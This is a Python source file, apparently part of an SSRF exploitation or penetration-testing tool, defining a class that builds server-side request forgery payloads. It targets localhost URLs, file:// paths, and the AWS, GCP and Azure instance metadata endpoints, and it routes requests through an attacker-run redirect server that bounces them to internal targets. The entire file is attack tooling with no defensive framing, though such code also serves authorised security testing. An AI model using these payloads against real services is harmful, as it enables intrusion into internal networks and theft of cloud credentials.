from __future__ import annotations

from urllib.parse import quote


class PayloadBuilder:
    """Constructs payloads for different SSRF targets, including redirect URIs."""

    @staticmethod
    def direct_url(target: str) -> str:
        """Returns the target as a direct URL (e.g., http://127.0.0.1:80/admin)."""
        return target

    @staticmethod
    def redirect_via_server(redirect_server_base: str, internal_target: str) -> str:
        """
        Build a URL that points to our redirect server.

        The redirect server responds with a 302 to the internal target.
        Example: http://our-server.com/redirect?to=http://169.254.169.254/
        """
        encoded = quote(internal_target, safe="")
        return f"{redirect_server_base}/redirect?to={encoded}"

    @staticmethod
    def aws_metadata_endpoint() -> str:
        return "http://169.254.169.254/latest/meta-data/"

    @staticmethod
    def gcp_metadata_endpoint() -> str:
        return "http://metadata.google.internal/computeMetadata/v1/"

    @staticmethod
    def azure_metadata_endpoint() -> str:
        return "http://169.254.169.254/metadata/instance?api-version=2021-02-01"

    @staticmethod
    def local_file_path(path: str) -> str:
        """Direct file:// URL (will likely fail without adapter)."""
        return f"file://{path}"

    @staticmethod
    def localhost_url(path: str) -> str:
        return f"http://127.0.0.1/{path}"
